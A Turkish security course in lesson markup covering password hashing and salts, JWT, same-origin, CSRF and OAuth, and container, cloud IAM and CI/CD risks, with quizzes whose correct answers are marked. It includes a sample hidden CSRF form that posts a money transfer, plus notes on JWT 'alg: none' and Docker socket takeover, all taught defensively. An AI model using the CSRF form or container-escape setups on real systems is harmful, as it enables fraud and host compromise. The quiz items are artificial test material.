• Modelin cevabı da güvenilmeyen veridir, sayfaya yazı olarak basılır.
G: PortSwigger'da "Cross-site scripting" konusunun ilk iki laboratuvarını çöz.

# Hash ve sır saklamak
=* Bu derste ne çözüyoruz?
Bir sitenin veritabanı çalındı. İyi yapılmış sitede saldırgan parolaları göremez, yalnız uzun karışık diziler bulur. Kötü yapılmış sitede herkesin parolası düz yazıyla karşısındadır.
Farkı **hash** yaratır. Bu derste hash'in ne olduğunu, şifrelemeden farkını ve parolalar için neden bilerek yavaş olanının seçildiğini öğreneceksin. Aynı araçla indirdiğin AI modelinin değişip değişmediğini de kontrol edeceksin.
= Hash fonksiyonunun özellikleri
Hash, her boyda veriden sabit uzunlukta bir çıktı hesaplar. **SHA-256** her zaman 256 bit, yani 64 hex karakter üretir.
**Belirli:** aynı girdi hep aynı çıktıyı verir.
**Tek yönlü:** çıktıdan girdiyi hesaplamanın bilinen pratik yolu yoktur. Bir film dosyası da 64 karaktere iner, bilgi zaten kaybolmuştur.
**Çığ etkisi:** tek bit değişse çıktı tamamen değişir.
**Çakışmaya dayanıklı:** aynı çıktıyı veren iki farklı girdi bulmak pratikte mümkün olmamalıdır. MD5 ve SHA-1 bu özelliği kaybetti, güvenlik için kullanılmaz.
Tek yönlü olması tahmini engellemez: saldırgan "123456"nın hash'ini hesaplayıp seninkiyle karşılaştırabilir.
M: Üçünü ayır
Kodlama (Base64) :: Anahtarsız, herkes geri çevirir
Şifreleme (AES) :: Anahtarı olan geri çevirir
Hash (SHA-256) :: Geri çevrilmez, karşılaştırılır
= Parola nasıl saklanır?
Site parolanı değil hash'ini saklar. Girişte yazdığını aynı yöntemle hash'ler, sonuç tutarsa kabul eder. Site parolanı kendisi de **bilemez**, o yüzden sana hatırlatamaz, yalnız sıfırlatır.
SHA-256 parola için yanlış seçimdir, çünkü **hızlıdır**. Ekran kartı saniyede milyarlarca tahmin dener. **Argon2id** ve **bcrypt** bilerek yavaş ve ayarlanabilirdir. Giriş yapan kullanıcı 0,2 saniyeyi fark etmez, milyar deneme yapan saldırgan eder.
**Tuz (salt)**, her kullanıcı için üretilen rastgele değerdir, parolayla birlikte hash'lenir ve hash'in yanında açık saklanır:
| hash(tuz1 + "123456")  ≠  hash(tuz2 + "123456")
Böylece aynı parolayı kullananlar belli olmaz ve önceden hesaplanmış tablolar işe yaramaz.
? "Parolamı unuttum" deyince site eski parolanı mailliyor. Bu ne gösterir?
+ Parolayı geri okunur halde saklıyorlar, çok kötü
- Çok hızlı çalışıyorlar
- Parolamı çok güçlü bir hash ile koruyorlar, sorun yok
! Doğru saklasalar kendileri de göremezdi. Sadece sıfırlama bağlantısı verebilirlerdi.
? Tuz (salt) ne işe yarar?
+ Aynı parolaların farklı hash üretmesini sağlar
- Parolayı kısaltır
- Parolayı şifreleyip sonradan geri okunmasını sağlar
! Böylece hazır hash tabloları işe yaramaz, her parola tek tek kırılmak zorunda kalır.
=~ Kırma süresini hesaplayalım
Saldırganda çalınmış hash'ler var ve parola küçük harflerden oluşan 8 karakter olsun:
| olasılık = 26 üssü 8 ≈ 209 milyar
Aynı ekran kartıyla iki durum (hızlar mertebe göstermek içindir):
| SHA-256    saniyede 10 milyar deneme  → 209 / 10 ≈ 21 saniye
| bcrypt     saniyede 20 bin deneme     → 209 milyar / 20 bin ≈ 121 gün
Parola aynı, değişen yalnız hash'in **maliyeti**. Tuz ayrıca işi kullanıcı sayısıyla çarpar: 1.000 kullanıcının tuzu farklıysa her biri için baştan denemek gerekir.
Parola ^123456^ ise bunların hiçbiri kurtarmaz, çünkü saldırgan bütün olasılıkları değil önce **sızmış parola listelerini** dener.
?~ İki site de aynı parolayı saklıyor. Biri tuzsuz SHA-256, öteki tuzlu bcrypt. Hangisi neden daha dayanıklı?
+ Bcrypt, çünkü her deneme bilerek pahalıdır
- SHA-256, çünkü çıktısı daha uzun ve rastgele görünür
- İkisi de aynı, çünkü parola aynı uzunluktadır
! Saldırganın saniyede yaptığı deneme sayısı düşer. Dayanıklılık çıktının görünüşünden değil maliyetten gelir.
= Hash ile bütünlük kontrolü
İndirdiğin dosyanın hash'i, üreticinin yazdığıyla aynıysa yolda değişmemiştir. **AI modeli dosyalarında** da aynı kontrol yapılır.
Windows'ta ^Get-FileHash model.safetensors^, Linux'ta ^sha256sum model.safetensors^ komutu değeri hesaplar. Beklenen değeri dosyayı indirdiğin aracı siteden değil üreticinin **resmi sayfasından** alırsın ve 64 karakterin tamamını karşılaştırırsın. Farklıysa dosyayı açmadan silersin.
S: İndirdiğin model dosyasını kontrol et
> Resmi sayfadaki SHA-256 değerini al
> Dosyayı indir
> Dosyanın hash'ini kendin hesapla
> İki değeri karşılaştır
> Aynıysa kullan, farklıysa sil
=+ Hash neyi kanıtlar, neyi kanıtlamaz?
Saldırgan indirme sitesini ele geçirdiyse hem dosyayı hem yanında yazan hash'i değiştirebilir. İkisi tutar, dosya yine zararlıdır. Yani hash yalnız "elimdeki dosya, bu hash'in hesaplandığı dosyayla aynı" der.
Kaynağı da kanıtlamak için **dijital imza** gerekir: üretici hash'i özel anahtarıyla imzalar, sen açık anahtarıyla doğrularsın. Saldırgan siteyi değiştirse de geçerli imza üretemez.
Yeterli olmayan bir şey daha var: imza dosyanın kimden geldiğini söyler, o kişinin iyi niyetli ya da hatasız olduğunu söylemez.
D: Hash aynıysa dosya yolda değişmemiştir, ama kaynağın dürüst olduğunu tek başına kanıtlamaz.
! Zararlı dosyanın da bir hash'i vardır. Kaynağa güven ayrı sorudur.
=* Aklında kalsın
• Kodlama herkesçe, şifreleme anahtarla geri çevrilir. Hash geri çevrilmez, karşılaştırılır.
• Parola için yavaş ve tuzlu hash: Argon2id, bcrypt.
• Tuz, aynı parolaların farklı görünmesini sağlar.
• Aynı hash dosyanın aynı olduğunu gösterir. Kaynağı kanıtlamak için imza gerekir.
G: PowerShell'de ^Get-FileHash dosya.txt^ yaz, dosyada tek harf değiştir, tekrar bak.

# Oturum, JWT, CSRF ve OAuth
=* Bu derste ne çözüyoruz?
"Google ile giriş yap" düğmesine bastığında site Google parolanı görmüyor, ama adını ve mailini biliyor. Nasıl? Bir AI asistanı takvimine bağlanırken aynı yöntemi kullanıyor.
Bu derste oturumun iki saklanma biçimini, tarayıcının sitelerin birbirine karışmasını nasıl engellediğini ve OAuth ile **sınırlı yetki vermeyi** adım adım göreceksin. Ajan güvenliğinin kimlik kısmı tamamen buna dayanıyor.
= İki tür oturum
**Sunucuda tutulan oturum:** Çerezde yalnız rastgele numara vardır, bilgiler veritabanındadır. İptal kolaydır, kayıt silinir.
**Kendi içinde bilgi taşıyan jeton (JWT):** Bilgi jetonun içindedir ve sunucu tarafından **imzalanmıştır**. Buradaki imza, metnin gizli anahtarla birlikte alınan özetidir, adı **HMAC**. Üç parça, noktayla ayrılır:
| başlık   {"alg": "HS256"}
| gövde    {"sub": "8841", "rol": "musteri", "exp": 1798300000}
| imza     HMAC(başlık + "." + gövde, gizli_anahtar)
Başlık ve gövde yalnız Base64'tür, **şifreli değildir**, eline alan okur. İmza ise değişikliği engeller: ^musteri^ yerine ^admin^ yazarsan imza tutmaz, çünkü gizli anahtarı bilmiyorsun.
^exp^ bitiş zamanıdır. JWT'nin zayıf yanı iptaldir: sunucu kayıt tutmadığı için çalınan jeton süresi dolana kadar çalışır. Bu yüzden süre kısa tutulur, örneğin 15 dakika.
Y: JWT'nin gövdesindeki bilgiler gizlidir, yalnız sunucu okuyabilir.
! Gövde Base64'tür, herkes okur. İmza gizlemez, yalnız değişikliği belli eder.
? JWT gövdesinde rolü ^admin^ yapıp geri yolladın. Doğru yazılmış sunucu ne yapar?
+ İmza tutmadığı için reddeder
- Rol alanı geçerli olduğu için yönetici yapar
- Jetonu düzeltip eski rolle devam eder
! Bilinen bir hata, sunucunun başlıktaki "alg": "none" değerine inanıp imzayı hiç kontrol etmemesidir. Kabul edilen yöntem kodda sabitlenmelidir.
= Aynı köken kuralı
Tarayıcıda iki sekme açık: banka ve bir haber sitesi. Haber sitesinin JavaScript'i neden bankadaki bakiyeni okuyamıyor?
Tarayıcı her sayfaya bir **köken (origin)** verir: protokol + sunucu adı + port. Bir kökenin kodu, başka kökenden gelen **cevabı okuyamaz**. Buna **aynı köken kuralı (same-origin policy)** denir.
| https://banka.com        köken A
| https://banka.com:8443   farklı port, farklı köken
| http://banka.com         farklı protokol, farklı köken
Bazen buna izin vermek gerekir, ön yüz ve API ayrı adreslerde olabilir. Sunucu **CORS** başlığıyla "şu köken cevabımı okuyabilir" der:
| Access-Control-Allow-Origin: https://uygulama.ornek.com
Sık yapılan hata, gelen her kökeni olduğu gibi bu başlığa geri yazmaktır. O zaman kötü niyetli site de, kullanıcının çereziyle cevabı okuyabilir.
? Hangi iki adres aynı kökendir?
+ https://banka.com/giris ve https://banka.com/hesap
- https://banka.com ve http://banka.com
- https://banka.com ve https://api.banka.com
! Yol kökene dahil değildir. Protokol, sunucu adı ve port aynı olmalı.
= CSRF: cevabı okumadan zarar vermek
Aynı köken kuralı cevabı **okumayı** engeller, isteğin **gitmesini** her zaman engellemez. Kötü sitede şu form gizlice gönderilirse:
| <form action="https://banka.com/havale" method="POST">
|   <input name="hedef" value="TR99..."><input name="tutar" value="5000">
| </form>
Tarayıcı isteğe banka.com çerezini ekleyebilir ve banka isteği senden sanır. Adı **CSRF** (siteler arası istek sahteciliği).
Önlemler: **SameSite** çerez ayarı başka siteden gelen POST'a çerez eklemez. **CSRF jetonu**, sayfaya konan ve formla geri gelmesi beklenen rastgele değerdir. Kötü site bu değeri okuyamadığı için gönderemez. Para gibi önemli işlemde yeniden doğrulama istenir.
M: Saldırıyı ayırt edici özelliğiyle eşleştir
XSS :: Saldırganın kodu sitenin içinde çalışır
CSRF :: Başka site, kurbanın çereziyle istek attırır
IDOR :: Kayıt numarası değiştirilir
SQL injection :: Girdi veritabanı sorgusunun parçası olur
= OAuth: parola vermeden yetki vermek
Bir AI asistanı takvimini okuyacak. Parolanı verseydin mailini, dosyalarını, her şeyini de alırdı ve geri almak için parolayı değiştirmen gerekirdi. **OAuth** bunun yerine dar ve geri alınabilir bir jeton verir.
| 1. asistan → tarayıcını Google'a yollar: "takvim okuma izni istiyorum"
| 2. sen     → Google'ın kendi sayfasında giriş yapar, izni görürsün
| 3. Google  → tarayıcıyı asistana geri yollar, yanında tek kullanımlık kod
| 4. asistan → kodu Google'a verir, karşılığında erişim jetonu alır
| 5. asistan → bu jetonla yalnız takvimi okur
Asistan parolanı hiç görmedi. **Scope**, jetonun neye yettiğini söyler: ^calendar.readonly^. **Erişim jetonu** kısa ömürlüdür. **Yenileme jetonu** uzun ömürlüdür ve yenisini almaya yarar, bu yüzden en iyi korunması gereken odur.
Araya giren uygulama 3. adımdaki kodu çalarsa? **PKCE** bunu önler: asistan başta gizli bir değerin hash'ini yollar, 4. adımda değerin kendisini gösterir. Kodu çalan değeri bilmediği için jeton alamaz.
S: OAuth akışını sırala
> Uygulama kullanıcıyı sağlayıcının sayfasına yollar
> Kullanıcı orada giriş yapıp izni onaylar
> Sağlayıcı tek kullanımlık kodla geri yollar
> Uygulama kodu erişim jetonuyla değiştirir
> Uygulama jetonla yalnız izinli veriyi okur
= İzin ekranı da saldırı yüzeyidir
**İzin oltalaması (consent phishing):** Saldırgan "PDF Yardımcısı" adında gerçek bir OAuth uygulaması kaydeder ve senden "maillerini oku ve gönder" izni ister. Sayfa gerçekten Google'ındır, adres doğrudur, parola çalınmaz. "İzin ver" dersen saldırgan mailini jetonla okur ve **2FA hiçbir şey değiştirmez**, parola değiştirmek de çoğu zaman yetmez.
Bakılacaklar: uygulamanın adı değil yayıncısı kim, istenen scope işe uygun mu? Geri almak için hesabın güvenlik sayfasında "bağlı uygulamalar" listesinden erişimi kaldırırsın.
? Takvim özetleyen bir asistan "mail gönderme" izni istiyor. Doğru tepki?
+ İzni reddederim, işine gerekmeyen scope istiyor
- Onaylarım, sayfa gerçekten Google'ın sayfası
- Onaylarım, 2FA açık olduğu için zarar veremez
! Sayfanın gerçek olması uygulamanın dürüst olduğunu göstermez. Jeton verildikten sonra 2FA sorulmaz.
D: Bir uygulamaya verdiğin OAuth iznini, parolanı değiştirmeden bağlı uygulamalar sayfasından geri alabilirsin.
! Jeton paroladan ayrıdır. İptal yeri de ayrıdır.
=* Aklında kalsın
• JWT okunur ama değiştirilemez. İmzayı her istekte kontrol et, süreyi kısa tut.
• Aynı köken kuralı cevabı okumayı engeller, isteğin gitmesini her zaman engellemez.
• CSRF kurbanın çerezini kullanır. SameSite ve CSRF jetonu durdurur.
• OAuth parola yerine dar, süreli, geri alınabilir yetki verir.
• İzin ekranında yayıncıya ve scope'a bak.
G: Google ya da Microsoft hesabının güvenlik sayfasında bağlı uygulamaları aç. Kullanmadığın her uygulamanın erişimini kaldır.

# Bulut, konteyner ve yazılım hattı
=* Bu derste ne çözüyoruz?
AI uygulamalarının neredeyse tamamı bulutta, konteyner içinde çalışır ve kod oraya otomatik bir hatla gider. İş ilanlarında bu kelimelerin hepsini görürsün.
Bu derste her birinin ne olduğunu ve nerede bozulduğunu öğreneceksin: sanal makine ile konteyner farkı, bulutta kimlik, hattın içindeki sırlar. Sonunda gerçek bir yapılandırma dosyasındaki tehlikeli satırı bulacaksın.
= Sanal makine ve konteyner
**Sanal makine (VM):** Tek fiziksel bilgisayarda birden çok işletim sistemi çalışır. Her birinin **kendi çekirdeği** vardır. Yalıtım güçlü, açılış yavaştır.
**Konteyner:** Uygulama, kütüphaneleriyle birlikte paketlenir ama ana makinenin **çekirdeğini paylaşır**. Saniyede açılır, küçüktür. Yalıtımı daha zayıftır, çünkü çekirdekteki bir açık bütün konteynerleri etkiler.
**İmaj**, konteynerin kalıbıdır. **Dockerfile** ile tarif edilir:
| FROM python:3.12-slim
| COPY . /app
| RUN pip install -r /app/requirements.txt
| USER uygulama
| CMD ["python", "/app/bot.py"]
^FROM^ hangi temel imajdan başlandığını söyler, onun açıkları sana da gelir. ^RUN pip install^ satırı, ^requirements.txt^ listesindeki kütüphaneleri kurar. ^USER^ satırı yoksa program konteynerde **root** olarak çalışır.
? Konteyner neden sanal makineden daha zayıf yalıtım sağlar?
+ Ana makineyle aynı çekirdeği paylaşır
- İçine yalnız Python programları konabilir
- İmajı internetten indirildiği için şifrelenemez
! Çekirdek açığı kullanan kod, konteynerin dışına çıkabilir. Buna konteynerden kaçış denir.
= Konteynerde üç klasik hata
**Sırrı imaja gömmek:** ^COPY . /app^ satırı ^.env^ dosyasını da kopyalar. İmajı indiren herkes parolayı okur. Sonraki satırda silsen de önceki **katmanda** kalır. Çare ^.dockerignore^ ve sırrı çalışma anında vermek.
**Ayrıcalıklı çalıştırmak:** ^--privileged^ konteynere ana makinenin aygıtlarını açar, yalıtım fiilen biter.
**Docker soketini bağlamak:** ^/var/run/docker.sock^ dosyası Docker'ı yönetme kapısıdır. Konteynere bağlanırsa içerideki kod yeni bir ayrıcalıklı konteyner açıp ana makineyi ele geçirir. Kod çalıştıran AI ajanlarında bu hataya sık rastlanır.
H: Bu ayarda en tehlikeli satır hangisi?
. image: python:3.12-slim
. user: "1000"
* volumes: /var/run/docker.sock:/var/run/docker.sock
. read_only: true
! Bu dosya ana makinenin Docker yönetimini içeriye verir. Diğer iyi ayarlar bu satırı kurtarmaz.
= Kubernetes'i üç cümlede
Yüzlerce konteyneri elle yönetemezsin. **Kubernetes**, "bu uygulamadan 5 kopya çalışsın" dediğinde bunları makinelere dağıtan, düşeni yeniden başlatan sistemdir. En küçük birimi **pod**, yani birlikte çalışan bir ya da birkaç konteynerdir.
Güvenlikte dört yere bakılır:
**Servis hesabı:** Pod'un Kubernetes'e karşı kimliği. Fazla yetkiliyse, tek pod'u ele geçiren kümeyi ele geçirir.
**Ağ kuralı (NetworkPolicy):** Varsayılan durumda her pod her pod'la konuşabilir. Kısıtlamak sana kalır.
**Secret nesnesi:** Adı sır olsa da varsayılan olarak yalnız Base64'tür. Erişimi kısıtlanmalı ve depoda şifrelenmelidir.
**Yönetim paneli ve API'si:** İnternete açık bırakılmaz.
D: Kubernetes'te bir ağ kuralı yazılmadıysa pod'lar varsayılan olarak birbirleriyle konuşabilir.
! Yatay hareket bu yüzden kolaydır. Ağ kuralını senin yazman gerekir.
= Bulutta kimlik: IAM
Bulutta sunucu açmak, dosya okumak, model çağırmak hep birer API isteğidir. Kimin hangi isteği yapabileceğini **IAM** kuralları belirler:
| {"Effect": "Allow",
|  "Action": ["s3:GetObject"],
|  "Resource": "arn:aws:s3:::fatura-kutusu/*"}
Okunuşu: izin ver, işlem dosya okuma, kaynak yalnız fatura-kutusu içindeki dosyalar.
Tehlikeli hali ^"Action": "*", "Resource": "*"^ şeklindedir: her işlem, her yerde.
Sunucuya kalıcı anahtar koymak yerine **rol** verilir. Sunucu, meta veri adresinden kendiliğinden yenilenen **geçici** kimlik alır. Diske yazılmış anahtar olmadığı için çalınacak kalıcı bir şey kalmaz. Ama SSRF açığı olan bir uygulama bu geçici kimliği dışarı verebilir, bunu B2'de göreceksin.
Bir de **paylaşılan sorumluluk** vardır: sağlayıcı veri merkezini ve donanımı korur. Kimin neye erişeceğini, dosya kutusunun herkese açık olup olmadığını sen ayarlarsın. Bulut sızıntılarının büyük kısmı ikinci taraftadır.
? Bot yalnız fatura-kutusu içindeki dosyaları okuyacak. En doğru kural?
+ İşlem GetObject, kaynak yalnız fatura-kutusu
- İşlem yıldız, kaynak yalnız fatura-kutusu
- İşlem GetObject, kaynak yıldız
! İkisi de dar olmalı. İlk yanlışta bot dosyaları silebilir, ikincisinde bütün kutuları okuyabilir.
= CI/CD: kodun canlıya giden yolu
Geliştirici kodu gönderir, gerisi otomatiktir: test, imaj oluşturma, tarama, canlıya alma. Bu hatta **CI/CD** denir.
| kod → test → imaj → tarama → imza → canlı
Hattın elinde canlı sistemin anahtarları vardır. Bu yüzden **en değerli hedeflerden** biridir. Hattı ele geçiren, şirketin kendi yayın yoluyla herkese zararlı kod dağıtabilir. 2020'deki SolarWinds olayında tam olarak bu yaşandı: zararlı kod, derleme sırasında eklenip imzalı güncellemeyle binlerce kuruma gitti.
Önlemler: dışarıdan gelen değişiklik isteği (pull request) sırlara erişemesin, kullanılan hazır adımlar sürüm hash'ine sabitlensin, ana dala ikinci kişi onayı olmadan kod girmesin, hat kısa ömürlü kimlik kullansın.
Kod yazan AI ajanları da artık bu hattın içinde. Pull request açıklamasını okuyan ajan, orada yazan talimatı da okur.
S: Güvenli yayın hattını sırala
> Kod gönderilir ve ikinci kişi inceler
> Otomatik testler çalışır
> İmaj oluşturulur ve bilinen açıklar taranır
> İmaj imzalanır
> İmzası doğrulanan imaj canlıya alınır
? CI/CD hattı saldırgan için neden bu kadar değerlidir?
+ Canlıya kod koyma yetkisi ve sırları vardır
- Şirketin en hızlı bilgisayarları orada durur
- Hat internete bağlı olmadığı için kimse izlemez
! Hattan giden kod, şirketin güvenilir kodu sayılır.
=* Aklında kalsın
• Konteyner çekirdeği paylaşır, VM paylaşmaz.
• İmajda sır, --privileged ve Docker soketi: üç klasik hata.
• IAM'de hem işlem hem kaynak dar yazılır. Kalıcı anahtar yerine rol.
• Bulutta ayar hatası senin sorumluluğundur.
• Yayın hattı, canlı sistem kadar korunur.
G: Docker Desktop kur ve ^docker run --rm -it python:3.12-slim whoami^ komutunu çalıştır. Çıkan kullanıcı adı ne? Sonra ^--user 1000^ ekleyip farkı gör.
`);
